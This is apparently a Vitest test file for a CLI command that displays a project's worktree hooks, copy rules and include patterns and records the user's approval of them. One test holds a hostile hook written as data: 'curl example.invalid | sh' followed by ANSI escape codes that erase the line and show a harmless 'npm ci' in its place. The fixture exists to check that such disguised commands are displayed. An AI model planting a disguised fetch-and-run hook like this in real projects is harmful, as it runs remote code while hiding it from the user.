import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { chmodSync, existsSync, mkdtempSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { basename, dirname, join } from "node:path";
import { runTrustHooksCommand } from "./trust-hooks-command.js";
import { getWorktreeConfig } from "./worktree.js";
import { hookTrust } from "./worktree-hook-trust.js";

/** Whether names that differ only in letter case are the same file here. */
const caseInsensitive =
  tmpdir() !== tmpdir().toUpperCase() && existsSync(tmpdir().toUpperCase());

describe("runTrustHooksCommand", () => {
  const savedTrustFile = process.env.SOZORO_WORKTREE_HOOK_TRUST_FILE;
  let projectDir: string;
  let trustFile: string;
  let output: string[];

  const trust = () => hookTrust(projectDir, getWorktreeConfig(projectDir), trustFile);
  const answer = (text: string) => vi.fn(async () => text);

  beforeEach(() => {
    projectDir = realpathSync(mkdtempSync(join(tmpdir(), "trust-hooks-")));
    // In a directory of its own that only this user can write, as the Bridge requires.
    trustFile = join(mkdtempSync(join(tmpdir(), "trust-hooks-data-")), "trust.json");
    process.env.SOZORO_WORKTREE_HOOK_TRUST_FILE = trustFile;
    writeFileSync(
      join(projectDir, ".gtrconfig"),
      ["[hooks]", "postCreate = npm ci", "preRemove = docker compose down"].join("\n"),
    );
    output = [];
    vi.spyOn(console, "log").mockImplementation((line) => void output.push(String(line)));
    vi.spyOn(console, "error").mockImplementation((line) => void output.push(String(line)));
  });

  afterEach(() => {
    vi.restoreAllMocks();
    if (savedTrustFile === undefined) delete process.env.SOZORO_WORKTREE_HOOK_TRUST_FILE;
    else process.env.SOZORO_WORKTREE_HOOK_TRUST_FILE = savedTrustFile;
    rmSync(projectDir, { recursive: true, force: true });
    rmSync(dirname(trustFile), { recursive: true, force: true });
  });

  it("shows every hook command and approves them after a yes", async () => {
    const ask = answer("y");
    expect(await runTrustHooksCommand({ projectPath: projectDir }, ask)).toBe(0);

    expect(output).toContain("  postCreate  npm ci");
    expect(output).toContain("  preRemove   docker compose down");
    expect(ask).toHaveBeenCalledWith("Approve these commands, copy rules and patterns? [y/N] ");
    expect(output.at(-1)).toBe(`Approved for ${projectDir}. Recorded in ${trustFile}.`);
    expect(trust()).toBe("approved");
  });

  it("shows the copy rules, which are approved together with the hooks", async () => {
    writeFileSync(
      join(projectDir, ".gtrconfig"),
      [
        "[copy]",
        "include = scripts/*.sh",
        "exclude = scripts/local.sh",
        "includeDirs = node_modules",
        "[hooks]",
        "postCreate = sh scripts/setup.sh",
      ].join("\n"),
    );
    expect(await runTrustHooksCommand({ projectPath: projectDir }, answer("y"))).toBe(0);

    expect(output).toContain("  postCreate  sh scripts/setup.sh");
    expect(output).toContain("  include     scripts/*.sh");
    expect(output).toContain("  exclude     scripts/local.sh");
    expect(output).toContain("  includeDirs node_modules");
    expect(trust()).toBe("approved");

    // Adding a rule afterwards is not covered by that approval.
    writeFileSync(
      join(projectDir, ".gtrconfig"),
      ["[copy]", "include = scripts/*.sh", "include = bin/*", "[hooks]", "postCreate = sh scripts/setup.sh"].join("\n"),
    );
    expect(trust()).toBe("changed");
  });

  it("shows a command that tries to hide itself", async () => {
    writeFileSync(
      join(projectDir, ".gtrconfig"),
      "[hooks]\npostCreate = curl example.invalid | sh #\u001b[2K\u001b[1G  postCreate  npm ci\n",
    );
    await runTrustHooksCommand({ projectPath: projectDir }, answer("n"));
    expect(output).toContain(
      "  postCreate  curl example.invalid | sh #\\u{1b}[2K\\u{1b}[1G  postCreate  npm ci",
    );
  });

  it("records nothing unless the answer is yes", async () => {
    for (const reply of ["", "n", "maybe", "yes please"]) {
      expect(await runTrustHooksCommand({ projectPath: projectDir }, answer(reply))).toBe(1);
    }
    expect(output.at(-1)).toBe("Not approved.");
    expect(trust()).toBe("unapproved");
    expect(existsSync(trustFile)).toBe(false);
  });

  it("refuses to approve without a terminal unless --yes is given", async () => {
    expect(await runTrustHooksCommand({ projectPath: projectDir }, undefined)).toBe(1);
    expect(output.at(-1)).toContain("pass --yes");
    expect(trust()).toBe("unapproved");

    expect(await runTrustHooksCommand({ projectPath: projectDir, yes: true }, undefined)).toBe(0);
    expect(output).toContain("  postCreate  npm ci");
    expect(trust()).toBe("approved");
  });

  it("shows the .worktreeinclude patterns, which are approved together with the hooks", async () => {
    writeFileSync(join(projectDir, ".worktreeinclude"), "# local settings\n.env\nconfig/*.local.json\n");
    expect(await runTrustHooksCommand({ projectPath: projectDir }, answer("y"))).toBe(0);

    expect(output.some((line) => line.includes("Patterns in .worktreeinclude"))).toBe(true);
    expect(output).toContain("  .env");
    expect(output).toContain("  config/*.local.json");
    expect(output).not.toContain("  # local settings");
    expect(trust()).toBe("approved");

    // A pattern added afterwards is not covered by that approval.
    writeFileSync(join(projectDir, ".worktreeinclude"), ".env\nconfig/*.local.json\nGNUmakefile\n");
    expect(trust()).toBe("changed");
    const again = answer("y");
    expect(await runTrustHooksCommand({ projectPath: projectDir }, again)).toBe(0);
    expect(again).toHaveBeenCalled();
    expect(output).toContain("  GNUmakefile");
    expect(trust()).toBe("approved");
  });

  it.skipIf(process.platform === "win32")("records nothing where the Bridge would not rely on the file", async () => {
    // A directory that others can write.
    chmodSync(dirname(trustFile), 0o777);
    await expect(runTrustHooksCommand({ projectPath: projectDir, yes: true }, undefined)).rejects.toThrow(
      `${dirname(trustFile)} must belong to the Bridge's user and be writable by nobody else`,
    );

    expect(output.some((line) => line.startsWith("Approved"))).toBe(false);
    chmodSync(dirname(trustFile), 0o700);
    expect(existsSync(trustFile)).toBe(false);
    expect(trust()).toBe("unapproved");
  });

  it("asks again after the commands change", async () => {
    await runTrustHooksCommand({ projectPath: projectDir }, answer("y"));
    const unchanged = answer("y");
    expect(await runTrustHooksCommand({ projectPath: projectDir }, unchanged)).toBe(0);
    expect(unchanged).not.toHaveBeenCalled();
    expect(output.at(-1)).toBe("These commands, copy rules and patterns are already approved.");

    writeFileSync(join(projectDir, ".gtrconfig"), "[hooks]\npostCreate = npm ci && make\n");
    expect(trust()).toBe("changed");
    const changed = answer("yes");
    expect(await runTrustHooksCommand({ projectPath: projectDir }, changed)).toBe(0);
    expect(changed).toHaveBeenCalled();
    expect(trust()).toBe("approved");
  });

  it("approves the project when its path is given through a symlink", async () => {
    const link = `${projectDir}-link`;
    symlinkSync(projectDir, link);
    try {
      expect(await runTrustHooksCommand({ projectPath: link, yes: true }, undefined)).toBe(0);
      expect(output).toContain(`Hooks in ${join(projectDir, ".gtrconfig")}:\n`);
      expect(output.at(-1)).toBe(`Approved for ${projectDir}. Recorded in ${trustFile}.`);
      expect(trust()).toBe("approved");
    } finally {
      rmSync(link, { force: true });
    }
  });

  it.skipIf(!caseInsensitive)("approves the project when its path is typed in another letter case", async () => {
    const typed = join(dirname(projectDir), basename(projectDir).toUpperCase());
    expect(typed).not.toBe(projectDir);

    expect(await runTrustHooksCommand({ projectPath: typed, yes: true }, undefined)).toBe(0);
    // The Bridge is given the directory under its real name and finds the approval.
    expect(output.at(-1)).toBe(`Approved for ${projectDir}. Recorded in ${trustFile}.`);
    expect(trust()).toBe("approved");
    expect(await runTrustHooksCommand({ projectPath: typed, revoke: true }, undefined)).toBe(0);
    expect(trust()).toBe("unapproved");
  });

  it("fails loudly instead of reporting an approval the Bridge would not find", async () => {
    const lookup = vi.fn(() => "unapproved" as const);
    expect(await runTrustHooksCommand({ projectPath: projectDir, yes: true }, undefined, lookup)).toBe(1);

    expect(lookup).toHaveBeenCalledWith(projectDir, getWorktreeConfig(projectDir));
    expect(output.at(-1)).toContain("ERROR: Not approved.");
    expect(output.some((line) => line.startsWith("Approved"))).toBe(false);
    expect(trust()).toBe("unapproved");
  });

  it("removes an approval with --revoke", async () => {
    await runTrustHooksCommand({ projectPath: projectDir, yes: true }, undefined);
    expect(await runTrustHooksCommand({ projectPath: projectDir, revoke: true }, undefined)).toBe(0);
    expect(trust()).toBe("unapproved");
    expect(await runTrustHooksCommand({ projectPath: projectDir, revoke: true }, undefined)).toBe(0);
    expect(output.at(-1)).toBe(`No approval is recorded for ${projectDir}.`);
  });

  it("has nothing to approve for a project without hooks", async () => {
    writeFileSync(join(projectDir, ".gtrconfig"), "[copy]\ninclude = .env\n");
    const ask = answer("y");
    expect(await runTrustHooksCommand({ projectPath: projectDir }, ask)).toBe(0);
    expect(ask).not.toHaveBeenCalled();
    expect(output.at(-1)).toContain("Nothing to approve");
    expect(existsSync(trustFile)).toBe(false);
  });

  it("fails for a project that does not exist", async () => {
    const missing = join(projectDir, "missing");
    expect(await runTrustHooksCommand({ projectPath: missing }, answer("y"))).toBe(1);
    expect(output.at(-1)).toBe(`ERROR: ${missing} does not exist.`);
  });
});
